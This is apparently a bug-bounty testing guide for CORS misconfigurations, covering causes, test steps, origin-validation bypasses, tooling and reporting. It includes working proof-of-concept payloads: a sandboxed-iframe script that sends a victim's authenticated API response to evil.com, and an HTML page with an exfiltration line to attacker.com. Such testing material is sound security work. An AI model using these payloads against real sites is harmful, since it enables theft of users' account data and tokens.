# CORS — Cross-Origin Resource Sharing Misconfiguration

## Overview
CORS misconfigurations allow malicious websites to make cross-origin requests to the target API using a victim's credentials, reading the response — effectively bypassing the Same-Origin Policy for authenticated content.

---

## Why It Happens
- `Access-Control-Allow-Origin` dynamically mirrors the request's `Origin` header without validation
- `null` origin whitelisted (browser sends `null` for sandboxed iframes)
- Regex matching is incomplete: `^https://target.com` matches `https://target.com.evil.com`
- Trusted subdomains have XSS vulnerabilities (XSS on subdomain → CORS bypass)
- `Access-Control-Allow-Credentials: true` combined with a permissive origin policy

---

## Testing Mindset
- CORS is only exploitable when `Access-Control-Allow-Credentials: true` — without credentials, the attacker can't access the victim's data
- The actual exploit requires the victim to visit an attacker-controlled page
- Look for reflected `Origin` headers and for `null` origin acceptance
- A trusted subdomain with XSS = full CORS bypass (XSS on sub.target.com works to read api.target.com)
- CORS misconfiguration on an unauthenticated endpoint = not exploitable

---

## Where To Test
- API endpoints returning sensitive data (`/api/user/profile`, `/api/account`, `/api/orders`)
- Authentication endpoints
- Internal API subdomains (`api.target.com`, `internal.target.com`)
- Admin API endpoints

---

## Testing Methodology

### Step 1 — Detect CORS Headers
Send a request with an `Origin` header and check the response:
```http
GET /api/user/me HTTP/1.1
Host: target.com
Origin: https://evil.com
Cookie: session=YOUR_SESSION
```

Look for in response:
```
Access-Control-Allow-Origin: https://evil.com   ← mirrors attacker origin → vulnerable
Access-Control-Allow-Credentials: true           ← credentials included → exploitable
```

### Step 2 — Test Origin Reflection
```
Origin: https://evil.com          → reflected? Vulnerable
Origin: https://target.com.evil.com   → reflected? Domain validation flaw
Origin: https://evilTarget.com    → reflected? Prefix-only check
Origin: https://notTarget.com     → reflected? No validation at all
```

### Step 3 — Test Null Origin
```http
Origin: null
```
Response: `Access-Control-Allow-Origin: null` + `Access-Control-Allow-Credentials: true` → exploitable via sandboxed iframe:
```html
<iframe sandbox="allow-scripts allow-top-navigation allow-forms"
  src='data:text/html,<script>
    var req = new XMLHttpRequest();
    req.open("GET", "https://target.com/api/user/me", true);
    req.withCredentials = true;
    req.onload = function() { location="https://evil.com/?data="+this.responseText; };
    req.send();
  </script>'>
</iframe>
```

### Step 4 — Test Subdomain-Based Trust
If the app trusts `*.target.com`:
- Find any XSS on any subdomain of `target.com`
- Use that XSS to make credentialed cross-origin requests to the main API
- Even a low-severity XSS on a forgotten subdomain becomes high-impact

### Step 5 — Test Pre-flight for Non-Simple Requests
For requests with custom headers (like `Authorization`):
```http
OPTIONS /api/user/me HTTP/1.1
Host: target.com
Origin: https://evil.com
Access-Control-Request-Method: GET
Access-Control-Request-Headers: Authorization
```
Check if the pre-flight response allows the method and header from your attacker origin.

### Step 6 — Build Exploit PoC
```html
<!DOCTYPE html>
<html>
<body>
<script>
var req = new XMLHttpRequest();
req.open('GET', 'https://target.com/api/user/me', true);
req.withCredentials = true;
req.onload = function() {
    document.getElementById('output').innerText = this.responseText;
    // Or exfiltrate: new Image().src = 'https://attacker.com/steal?d=' + btoa(this.responseText);
};
req.send();
</script>
<pre id="output"></pre>
</body>
</html>
```
Host this page and have a victim visit it while logged into target.com.

---

## Filter / WAF / Validation Bypass

Origin validation is frequently a fragile string check. Attack the regex/substring logic rather than a wide-open `*`.

- **Prefix / suffix trust**: if it reflects any origin ending in `target.com`, try `attacker-target.com`, `targetxcom.attacker.com`, `target.com.attacker.com`.
- **Substring match**: `nottarget.com`, `target.com.evil.net`, `eviltarget.com`.
- **Trailing-dot / case**: `https://target.com.` or `https://TARGET.com` may pass a loose comparison.
- **Null origin**: force `Origin: null` via a sandboxed iframe (`<iframe sandbox="allow-scripts" srcdoc=...>`), `data:`/`blob:` navigation, or a redirect chain.
- **Scheme downgrade**: `http://` vs `https://`, or non-standard ports, that the allowlist forgot.
- **Subdomain takeover pivot**: a dangling trusted subdomain in the allowlist becomes a usable origin.
- **Special characters in parser gaps**: `https://target.com%60.evil.com`, backtick/underscore tricks that browsers and the server parse differently.

Only credentialed reflection (`Access-Control-Allow-Credentials: true` + reflected origin) is impactful — confirm both before reporting.

---

## Practical Test Cases

- `Origin: https://evil.com` on every authenticated API endpoint → reflected?
- `Origin: https://target.com.evil.com` → prefix check bypass?
- `Origin: null` → null origin accepted with credentials?
- `Origin: https://EVIL.com` → case-insensitive match?
- OPTIONS pre-flight with `Origin: https://evil.com` → method/header allowed?
- Check all subdomains for CORS headers — internal APIs often most permissive
- Test mobile API endpoints specifically — they often have more permissive CORS

---

## Burp Suite Testing

- **Proxy → HTTP History**: filter for `Access-Control-Allow-Origin` in responses
- **Repeater**: add `Origin: https://evil.com` to every sensitive request, observe response
- **Scanner**: detects basic CORS misconfigurations
- **Logger**: search response headers for CORS-related entries

---

## Automation Ideas

```bash
# cors-scanner
python3 cors_scanner.py -u https://target.com/api/user/me \
  -H "Cookie: session=YOUR_SESSION"

# nuclei
nuclei -u https://target.com -t vulnerabilities/cors/

# Manual with curl
curl -s -I "https://target.com/api/user/me" \
  -H "Origin: https://evil.com" \
  -H "Cookie: session=YOUR_SESSION" | grep -i "access-control"
```

---

## Common Developer Mistakes

- `header("Access-Control-Allow-Origin: " . $_SERVER['HTTP_ORIGIN'])` — reflects all origins blindly
- Regex: `^https://.*target\.com` — matches `https://eviltarget.com`
- Wildcard `*` with `Access-Control-Allow-Credentials: true` — browsers block this, but some implementations still send credentials
- Trusting `null` origin to support local file testing
- Not removing development CORS rules before production deployment

---

## Real Bug Bounty Scenarios

- **Reflected origin**: API mirrors any `Origin` header with `credentials: true` → attacker's page reads victim's profile JSON including session tokens
- **Subdomain trust + XSS**: old marketing subdomain `campaign.target.com` has reflected XSS; main API trusts `*.target.com` → XSS on subdomain reads victim's private data from main API
- **Null origin**: `Origin: null` accepted with credentials → sandboxed iframe exploit reads account data

---

## Chaining Opportunities

- **CORS + XSS on subdomain → Full API access**
- **CORS + CSRF → Read CSRF tokens → Bypass CSRF protection**
- **CORS + Information Disclosure → Read private API data**
- **CORS + ATO → Read session/auth tokens from API response**

---

## Reporting Notes

- **Impact**: reads victim's authenticated API responses — account data, tokens, PII
- **Evidence**: working PoC HTML page that reads victim's data; screenshot showing data in attacker-controlled page
- **Severity**: P2 if sensitive data exposed with credentials; P3 if no credentials or only public data
